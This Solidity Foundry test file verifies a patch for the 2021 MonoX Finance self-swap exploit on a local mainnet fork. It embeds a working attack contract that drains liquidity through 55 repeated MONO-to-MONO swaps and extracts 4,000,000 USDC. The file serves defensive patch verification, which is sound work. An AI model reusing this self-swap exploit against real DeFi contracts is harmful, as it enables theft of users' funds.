// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the MonoX Finance self-swap exploit (Nov 2021).
//
// The fix (patch/fix.diff): Monoswap.swapIn() and swapOut() start with
// `require (tokenIn != tokenOut, "MonoX:SAME_SWAP_TOKEN");`, the check MonoX's relaunched
// Monoswap ships. The patched runtime in patch/runtime/<address>.hex is the patched source
// (patch/src/...) compiled with the on-chain implementation's exact compiler settings; it is
// built by crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM
// Playground runs in "Patched" mode. It is etched over the Monoswap implementation
// (0x66e7…), behind the router proxy 0xC36a….
//
// Run: _shared/run_poc.sh 2021-11-Mono_exp --match-path test/Mono_patch.sol -vv

interface IERC20Like {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
}

interface IWETHLike is IERC20Like {
    function deposit() external payable;
}

interface IMonoswapLike {
    function swapExactTokenForToken(
        address tokenIn,
        address tokenOut,
        uint256 amountIn,
        uint256 amountOutMin,
        address to,
        uint256 deadline
    ) external returns (uint256 amountOut);

    function swapTokenForExactToken(
        address tokenIn,
        address tokenOut,
        uint256 amountInMax,
        uint256 amountOut,
        address to,
        uint256 deadline
    ) external returns (uint256 amountIn);

    function addLiquidity(address _token, uint256 _amount, address to) external returns (uint256 liquidity);

    function removeLiquidity(address _token, uint256 liquidity, address to, uint256 minVcashOut, uint256 minTokenOut)
        external
        returns (uint256 vcashOut, uint256 tokenOut);

    function getAmountOut(address tokenIn, address tokenOut, uint256 amountIn)
        external
        view
        returns (uint256 tokenInPrice, uint256 tokenOutPrice, uint256 amountOut, uint256 tradeVcashValue);

    function pools(address)
        external
        view
        returns (uint256, uint256, address, uint8, uint112, uint112, uint112, uint256, uint256);
}

interface IMonoXPoolLike {
    function balanceOf(address account, uint256 id) external view returns (uint256);
}

address constant WETH = 0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2;
address constant USDC = 0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48;
address constant MONO = 0x2920f7d6134f4669343e70122cA9b8f19Ef8fa5D;
address constant MONOSWAP = 0xC36a7887786389405EA8DA0B87602Ae3902B88A1; // proxy
address constant MONOSWAP_IMPL = 0x66e7d7839333f502df355f5bd87aEA24BAC2eE63; // vulnerable implementation
address constant MONOXPOOL = 0x59653E37F8c491C3Be36e5DD4D503Ca32B5ab2f4; // shared vault
address constant FEE_TO_EOA = 0xab5167e8cC36A3a91Fd2d75C6147140cd1837355; // Monoswap feeTo = deployer EOA

/// The DeFiHackLabs attack from test/Mono_exp.sol (testExploit and its helpers), moved into
/// its own contract so it can run against both versions. Logic and constants are unchanged;
/// the 4,000,000 USDC go to `profitTo`.
contract MonoAttacker {
    address constant USER_1 = 0x7B9aa6ED8B514C86bA819B99897b69b608293fFC;
    address constant USER_2 = 0x81D98c8fdA0410ee3e9D7586cB949cD19FA4cf38;
    address constant USER_3 = 0xab5167e8cC36A3a91Fd2d75C6147140cd1837355;

    IMonoswapLike constant monoswap = IMonoswapLike(MONOSWAP);
    IMonoXPoolLike constant monopool = IMonoXPoolLike(MONOXPOOL);

    function run(address profitTo) external payable {
        IERC20Like(MONO).approve(MONOSWAP, type(uint256).max);
        IWETHLike(WETH).deposit{value: msg.value}();
        IWETHLike(WETH).approve(MONOSWAP, 0.1 ether);
        monoswap.swapExactTokenForToken(WETH, MONO, 0.1 ether, 1, address(this), block.timestamp);

        // removeLiquidity_From_3_Users
        monoswap.removeLiquidity(MONO, monopool.balanceOf(USER_1, 10), USER_1, 0, 1);
        monoswap.removeLiquidity(MONO, monopool.balanceOf(USER_2, 10), USER_2, 0, 1);
        monoswap.removeLiquidity(MONO, monopool.balanceOf(USER_3, 10), USER_3, 0, 1);

        monoswap.addLiquidity(MONO, 196_875_656, address(this));

        // Swap_Mono_for_Mono_55_Times
        for (uint256 i = 0; i < 55; i++) {
            (,,,,,, uint112 poolMono,,) = monoswap.pools(MONO);
            monoswap.swapExactTokenForToken(MONO, MONO, poolMono - 1, 0, address(this), block.timestamp);
        }

        // Swap_Mono_For_USDC
        monoswap.swapTokenForExactToken(
            MONO, USDC, IERC20Like(MONO).balanceOf(address(this)), 4_000_000_000_000, profitTo, block.timestamp
        );
    }

    function onERC1155Received(address, address, uint256, uint256, bytes calldata) external pure returns (bytes4) {
        return 0xf23a6e61;
    }

    receive() external payable {}
}

contract MonoPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x66e7d7839333f502df355f5bd87aea24bac2ee63.hex";
    IMonoswapLike constant monoswap = IMonoswapLike(MONOSWAP);

    address profitTo = makeAddr("profitTo");

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 13_715_025); // same fork block as test/Mono_exp.sol
        // anvil_state.json stores the code of Monoswap's feeTo, the deployer EOA 0xab51…7355,
        // as "0x00" instead of "0x" (a dump artifact), so MonoXPool's ERC1155 mint to it calls
        // onERC1155Received on a 1-byte STOP contract and reverts; that is why test/Mono_exp.sol
        // fails offline. At block 13,715,025 it is a plain EOA (the Playground bundle has
        // code "0x"); restore that for the control and patched runs alike.
        vm.etch(FEE_TO_EOA, "");
        vm.label(MONOSWAP, "Monoswap");
        vm.label(MONOSWAP_IMPL, "MonoswapImpl");
        vm.label(MONOXPOOL, "MonoXPool");
    }

    function _applyPatch() internal {
        vm.etch(MONOSWAP_IMPL, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _monoPrice() internal view returns (uint256 price) {
        (,,,,,,, price,) = monoswap.pools(MONO);
    }

    function _deployAttacker() internal returns (MonoAttacker attacker) {
        attacker = new MonoAttacker{salt: bytes32(uint256(0x4d6f6e6f))}();
        vm.deal(address(this), 0.1 ether);
    }

    /// Control: the unpatched Monoswap is drained (same attack, same fork block).
    function test_vulnerable_selfSwapDrainsUsdc() public {
        uint256 vaultUsdcBefore = IERC20Like(USDC).balanceOf(MONOXPOOL);
        uint256 priceBefore = _monoPrice();
        MonoAttacker attacker = _deployAttacker();
        attacker.run{value: 0.1 ether}(profitTo);

        emit log_named_uint("vulnerable: MONO price before", priceBefore);
        emit log_named_uint("vulnerable: MONO price after", _monoPrice());
        emit log_named_decimal_uint("vulnerable: USDC to attacker", IERC20Like(USDC).balanceOf(profitTo), 6);
        emit log_named_decimal_uint(
            "vulnerable: MonoXPool USDC lost", vaultUsdcBefore - IERC20Like(USDC).balanceOf(MONOXPOOL), 6
        );
        assertEq(IERC20Like(USDC).balanceOf(profitTo), 4_000_000e6, "attacker drains 4,000,000 USDC");
        assertGt(_monoPrice(), priceBefore * 1e10, "MONO price ratcheted up by > 1e10x");
    }

    /// The patched Monoswap: the first MONO->MONO swap reverts; nothing is drained.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 vaultUsdcBefore = IERC20Like(USDC).balanceOf(MONOXPOOL);
        uint256 priceBefore = _monoPrice();
        MonoAttacker attacker = _deployAttacker();

        vm.expectRevert(bytes("MonoX:SAME_SWAP_TOKEN"));
        attacker.run{value: 0.1 ether}(profitTo);

        emit log_named_uint("patched: MONO price", _monoPrice());
        emit log_named_decimal_uint("patched: MonoXPool USDC", IERC20Like(USDC).balanceOf(MONOXPOOL), 6);
        assertEq(IERC20Like(USDC).balanceOf(profitTo), 0, "no USDC to the attacker");
        assertEq(IERC20Like(USDC).balanceOf(MONOXPOOL), vaultUsdcBefore, "MonoXPool keeps its USDC");
        assertEq(_monoPrice(), priceBefore, "MONO price unchanged");

        // The exact-output entry point (swapOut) rejects a self-swap too.
        deal(MONO, address(this), 10e18);
        IERC20Like(MONO).approve(MONOSWAP, type(uint256).max);
        vm.expectRevert(bytes("MonoX:SAME_SWAP_TOKEN"));
        monoswap.swapTokenForExactToken(MONO, MONO, 10e18, 1e18, address(this), block.timestamp);
    }

    /// The patch keeps normal swaps working: WETH->MONO pays the quoted amount, and an
    /// exact-output MONO->USDC swap delivers exactly the requested USDC.
    function test_patched_normalSwapsStillWork() public {
        _applyPatch();
        address alice = makeAddr("alice");
        vm.deal(alice, 1 ether);

        vm.startPrank(alice);
        IWETHLike(WETH).deposit{value: 1 ether}();
        IWETHLike(WETH).approve(MONOSWAP, type(uint256).max);
        IERC20Like(MONO).approve(MONOSWAP, type(uint256).max);

        (,, uint256 quoted,) = monoswap.getAmountOut(WETH, MONO, 1 ether);
        uint256 monoOut = monoswap.swapExactTokenForToken(WETH, MONO, 1 ether, 1, alice, block.timestamp);
        assertEq(monoOut, quoted, "WETH->MONO pays the quote");
        assertEq(IERC20Like(MONO).balanceOf(alice), monoOut, "alice received her MONO");
        assertGt(monoOut, 100e18, "1 ETH buys > 100 MONO at ~5.2 vCASH/MONO");

        uint256 monoIn = monoswap.swapTokenForExactToken(MONO, USDC, monoOut, 100e6, alice, block.timestamp);
        vm.stopPrank();

        assertEq(IERC20Like(USDC).balanceOf(alice), 100e6, "alice received exactly 100 USDC");
        assertEq(IERC20Like(MONO).balanceOf(alice), monoOut - monoIn, "MONO debited by the quoted input");
        assertGt(monoIn, 15e18, "100 USDC costs a fair ~19 MONO, not dust");
        emit log_named_decimal_uint("patched: MONO for 1 WETH", monoOut, 18);
        emit log_named_decimal_uint("patched: MONO paid for 100 USDC", monoIn, 18);
    }
}
